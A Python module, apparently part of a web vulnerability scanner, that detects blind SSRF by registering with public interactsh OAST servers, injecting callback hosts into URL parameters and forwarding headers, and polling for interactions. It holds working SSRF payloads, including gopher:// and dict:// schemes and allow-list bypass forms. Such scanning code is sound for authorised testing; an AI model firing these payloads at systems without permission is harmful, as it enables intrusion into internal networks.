
import re
import json
import time
import base64
import uuid
import secrets
import threading
import urllib.request
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
from concurrent.futures import ThreadPoolExecutor, as_completed

from core.http_client import get_text, get_response
from core.normalizer import plain_http_hosts
from core.url_constructor import destructive, options_only
from core.runner import skip_requested, reset_skip
from core.i18n import t

try:
    import warnings as _warnings

    try:
        from cryptography.utils import CryptographyDeprecationWarning as _CDW
        _warnings.filterwarnings("ignore", category=_CDW)
    except Exception:
        pass
    from cryptography.hazmat.primitives.asymmetric import rsa, padding
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms
    from cryptography.hazmat.primitives.ciphers.modes import CTR as _CTR

    try:
        from cryptography.hazmat.decrepit.ciphers.modes import CFB as _CFB
    except Exception:
        from cryptography.hazmat.primitives.ciphers.modes import CFB as _CFB
    _CRYPTO_OK = True
except Exception:
    _CRYPTO_OK = False

_OAST_SERVERS = ["oast.pro", "oast.live", "oast.site", "oast.online", "oast.fun", "oast.me"]

_ZBASE32 = "ybndrfg8ejkmcpqxot1uwisza345h769"

_SSRF_PARAMS = {
    "url", "uri", "link", "redirect", "redirect_url", "redirect_uri", "redirecturl",
    "callback", "callback_url", "callbackurl", "webhook", "webhook_url", "dest",
    "destination", "continue", "return", "return_url", "returnurl", "returnto",
    "next", "next_url", "image", "image_url", "imageurl", "img", "img_url", "imgurl",
    "avatar", "avatar_url", "feed", "feed_url", "host", "domain", "site", "target",
    "to", "out", "path", "reference", "ref", "file", "document", "load", "fetch",
    "proxy", "remote", "source", "src", "open", "preview", "upstream", "uri_ref",
    "forward", "goto", "dns", "port", "checkout_url", "ret", "r", "redir", "location",

    "endpoint", "service", "resource", "origin", "page_url", "data_url", "callback_uri",
    "req", "request", "filename", "template", "domainname", "imageurl", "fileurl",
    "sourceurl", "targeturl", "pageurl", "feedurl", "rss", "gateway", "api_url",
}

_SSRF_HEADERS = [
    ("X-Forwarded-Host", "host"), ("X-Forwarded-Server", "host"), ("X-Host", "host"),
    ("Forwarded", "forwarded"), ("Referer", "url"), ("X-Forwarded-For", "host"),
    ("True-Client-IP", "host"), ("X-Real-IP", "host"), ("CF-Connecting-IP", "host"),
    ("X-Originating-IP", "host"), ("X-Client-IP", "host"), ("Via", "via"),

    ("X-Wap-Profile", "url"), ("Profile", "url"), ("Destination", "url"),
    ("X-HTTP-DestinationURL", "url"), ("Proxy-Host", "host"), ("Request-Uri", "url"),
    ("X-Forwarded-Proto", "host"), ("Base-Url", "url"), ("Http-Url", "url"),
]

_STATIC = re.compile(r"\.(?:css|js|png|jpe?g|gif|svg|ico|woff2?|ttf|eot|mp4|webm|pdf)(?:\?|$)", re.I)

_PAYLOAD_VARIANTS = [
    ("http",       lambda h, apex: f"http://{h}"),
    ("bare-host",  lambda h, apex: h),
    ("proto-rel",  lambda h, apex: f"//{h}"),
    ("https",      lambda h, apex: f"https://{h}"),

    ("gopher",     lambda h, apex: f"gopher://{h}/"),
    ("dict",       lambda h, apex: f"dict://{h}/"),
]

_BYPASS_VARIANTS = [
    ("at-bypass",     lambda h, apex: f"http://{apex}@{h}"),
    ("path-bypass",   lambda h, apex: f"http://{h}/{apex}"),
    ("dot-bypass",    lambda h, apex: f"http://{apex}.{h}"),
    ("frag-bypass",   lambda h, apex: f"http://{h}#{apex}"),
    ("frag-at",       lambda h, apex: f"http://{h}#@{apex}"),
    ("query-at",      lambda h, apex: f"http://{h}?@{apex}"),
    ("subdomain-cnf", lambda h, apex: f"http://{apex}x.{h}"),
    ("backslash",     lambda h, apex: f"http://{apex}\\@{h}"),
]

class InteractshClient:

    def __init__(self, server=None):
        self.servers = [server] if server else list(_OAST_SERVERS)
        self.server = self.servers[0]
        # An xid like that of the original client (12 bytes in base32hex): servers check the format of the ID.
        self.correlation_id = base64.b32hexencode(secrets.token_bytes(12)).decode().rstrip("=").lower()
        self.secret = str(uuid.uuid4())
        self._priv = None
        self.registered = False
        self.unreadable = 0         # interactions that arrived but could not be decrypted

    def register(self):
        """Registers at the first server that answers."""
        for self.server in self.servers:
            if self._register():
                return True
        return False

    def _register(self):
        if not _CRYPTO_OK:
            return False
        try:
            self._priv = rsa.generate_private_key(public_exponent=65537, key_size=2048)
            pub_pem = self._priv.public_key().public_bytes(
                encoding=serialization.Encoding.PEM,
                format=serialization.PublicFormat.SubjectPublicKeyInfo)
            body = json.dumps({
                "public-key": base64.b64encode(pub_pem).decode(),
                "secret-key": self.secret,
                "correlation-id": self.correlation_id,
            }).encode()
            req = urllib.request.Request(
                f"https://{self.server}/register", data=body,
                headers={"Content-Type": "application/json"}, method="POST")
            with urllib.request.urlopen(req, timeout=15) as r:
                self.registered = (r.status == 200)
            return self.registered
        except Exception:
            return False

    def new_host(self):
        rnd = "".join(secrets.choice(_ZBASE32) for _ in range(13))
        return f"{self.correlation_id}{rnd}.{self.server}", rnd

    def poll(self):
        if not self.registered or not self._priv:
            return []
        try:
            raw = get_text(
                f"https://{self.server}/poll?id={self.correlation_id}&secret={self.secret}",
                timeout=20, retries=2, expect_json=True)
            if not raw:
                return []
            data = json.loads(raw)
        except Exception:
            return []
        enc_aes = data.get("aes_key")
        items = data.get("data") or []
        if not enc_aes or not items:
            return []
        try:
            aes_key = self._priv.decrypt(
                base64.b64decode(enc_aes),
                padding.OAEP(mgf=padding.MGF1(algorithm=hashes.SHA256()),
                             algorithm=hashes.SHA256(), label=None))
        except Exception:
            return []
        out = []
        for it in items:
            try:
                blob = base64.b64decode(it)
                iv, ct = blob[:16], blob[16:]
                obj = None
                for mode in (_CTR, _CFB):           # CTR since interactsh 1.2; older private servers use CFB
                    dec = Cipher(algorithms.AES(aes_key), mode(iv)).decryptor()
                    try:
                        obj = json.loads(dec.update(ct) + dec.finalize())
                        break
                    except ValueError:
                        continue
                if not isinstance(obj, dict):
                    self.unreadable += 1
                    continue
                out.append({
                    "protocol": obj.get("protocol", ""),
                    "full_id": obj.get("full-id", "") or obj.get("unique-id", ""),
                    "remote": obj.get("remote-address", ""),
                })
            except Exception:
                continue
        return out

def _param_targets(datastore, cap=200):
    seen, targets = set(), []
    for u in datastore.get_values("url"):
        if not u.startswith("http") or "?" not in u or "=" not in u or destructive(u):
            continue
        try:
            pr = urlparse(u)
        except Exception:
            continue
        if _STATIC.search(pr.path or ""):
            continue
        try:
            qs = parse_qs(pr.query, keep_blank_values=True)
        except Exception:
            continue
        for param in qs:
            if param.lower() not in _SSRF_PARAMS:
                continue
            sig = (pr.netloc.lower(), pr.path, param.lower())
            if sig in seen:
                continue
            seen.add(sig)
            targets.append((u, param))
            if len(targets) >= cap:
                return targets

    _http_hosts = plain_http_hosts(datastore)
    for v in datastore.get_values("meta"):
        if not v.startswith("js_live="):
            continue
        parts = v[len("js_live="):].split("|")
        if len(parts) < 3:
            continue
        host, ep = parts[0], parts[2]
        if "?" not in ep or "=" not in ep or not host or options_only(ep) or destructive(ep):
            continue
        u = f"{'http' if host in _http_hosts else 'https'}://{host}{ep if ep.startswith('/') else '/' + ep}"
        try:
            pr = urlparse(u)
        except Exception:
            continue
        if _STATIC.search(pr.path or ""):
            continue
        try:
            qs = parse_qs(pr.query, keep_blank_values=True)
        except Exception:
            continue
        for param in qs:
            if param.lower() not in _SSRF_PARAMS:
                continue
            sig = (pr.netloc.lower(), pr.path, param.lower())
            if sig in seen:
                continue
            seen.add(sig)
            targets.append((u, param))
            if len(targets) >= cap:
                return targets
    return targets

def _live_host_urls(datastore, cap=40):
    seen, out = set(), []
    for u in datastore.get_values("url"):
        if not u.startswith("http"):
            continue
        try:
            pr = urlparse(u)
        except Exception:
            continue
        h = pr.netloc.lower()
        if not h or h in seen or _STATIC.search(pr.path or "") or destructive(u):
            continue
        seen.add(h)
        out.append(u)
        if len(out) >= cap:
            break
    return out

def _inject_url(url, param, payload_value):
    try:
        pr = urlparse(url)
        qs = parse_qs(pr.query, keep_blank_values=True)
        qs[param] = [payload_value]
        new_q = urlencode(qs, doseq=True)
        return urlunparse((pr.scheme, pr.netloc, pr.path, pr.params, new_q, pr.fragment))
    except Exception:
        return None

def check_oob(datastore, progress, threads=15, wait=25, timeout=8, server=None,
              variants=True, poll_interval=6, domain=None, headers=True):
    if not _CRYPTO_OK:
        progress.finish("oob:ssrf", "error", t("cryptography kutuphanesi yok (OOB atlandi)",
                                                "cryptography library missing (OOB skipped)"))
        return {"found": 0}

    reset_skip()
    targets = _param_targets(datastore)
    hdr_urls = _live_host_urls(datastore) if headers else []
    if not targets and not hdr_urls:
        progress.finish("oob:ssrf", "ok", t("enjekte edilecek yuzey yok",
                                            "no injectable surface"))
        return {"found": 0}

    client = InteractshClient(server=server)
    if not client.register():
        progress.finish("oob:ssrf", "error",
                        t("OAST sunucusuna kayit basarisiz (ag/erisim)",
                          "OAST server registration failed (network/access)"))
        return {"found": 0}

    apex = (domain or "").lower().strip() or None
    payloads = list(_PAYLOAD_VARIANTS) if variants else _PAYLOAD_VARIANTS[:1]
    if variants and apex:
        payloads += _BYPASS_VARIANTS
    mapping = {}
    lock = threading.Lock()

    def _fire_param(url, param):
        for vlabel, vfn in payloads:
            if skip_requested():
                return
            host, rnd = client.new_host()
            with lock:
                mapping[rnd] = (param, url, vlabel)
            inj = _inject_url(url, param, vfn(host, apex))
            if inj:
                try:

                    get_response(inj, timeout=timeout, retries=1, follow_redirects=False)
                except Exception:
                    pass

    def _fire_header(url):
        for hname, htype in _SSRF_HEADERS:
            if skip_requested():
                return
            host, rnd = client.new_host()
            with lock:
                mapping[rnd] = (f"header:{hname}", url, "header")
            val = {"url": f"http://{host}/", "forwarded": f"for={host};host={host};proto=http", "via": f"1.1 {host}"}.get(htype, host)
            try:

                get_response(url, timeout=timeout, retries=1, headers={hname: val}, follow_redirects=False)
            except Exception:
                pass

    jobs = [("p", u, p) for u, p in targets] + [("h", u, None) for u in hdr_urls]
    with ThreadPoolExecutor(max_workers=threads) as pool:
        futs = []
        for kind, u, p in jobs:
            futs.append(pool.submit(_fire_param, u, p) if kind == "p"
                        else pool.submit(_fire_header, u))

        for fut in as_completed(futs):
            if skip_requested():
                for f in futs:
                    f.cancel()
                break

    hits = {}

    def _drain():
        for it in client.poll():
            fid = (it.get("full_id") or "").lower()

            idx = fid.find(client.correlation_id)
            if idx == -1:
                continue
            rnd = fid[idx + len(client.correlation_id):][:13]
            hit = mapping.get(rnd)
            if not hit:
                continue
            param, url, vlabel = hit
            proto = it.get("protocol", "oob")
            # The DNS query comes before the request; the request says more, so it wins.
            old = hits.get((param, url))
            if old is None or old[0] == "dns" != proto:
                hits[(param, url)] = (proto, vlabel)

    deadline = time.time() + max(0, wait)
    while time.time() < deadline:
        if skip_requested():
            break

        slept = 0.0
        step = 0.3
        while slept < poll_interval and time.time() < deadline:
            if skip_requested():
                break
            time.sleep(min(step, max(0.05, deadline - time.time())))
            slept += step
        _drain()
    _drain()
    for (param, url), (proto, vlabel) in hits.items():
        datastore.add("meta", f"oob_ssrf={param}|{url}|{proto}|{vlabel}", "oob")
    found = len(hits)
    n_dns = sum(proto == "dns" for proto, _v in hits.values())
    lost = t(f" · {client.unreadable} etkileşim çözülemedi", f" · {client.unreadable} interactions could not be decrypted") if client.unreadable else ""
    progress.finish("oob:ssrf", "ok",
                    t(f"{len(targets)} param + {len(hdr_urls)} host × payload → {found - n_dns} DOĞRULANMIŞ blind SSRF, "
                      f"{n_dns} yalnızca DNS sorgusu",
                      f"{len(targets)} params + {len(hdr_urls)} hosts × payloads → {found - n_dns} CONFIRMED blind SSRF, "
                      f"{n_dns} DNS queries only") + lost)
    return {"found": found}
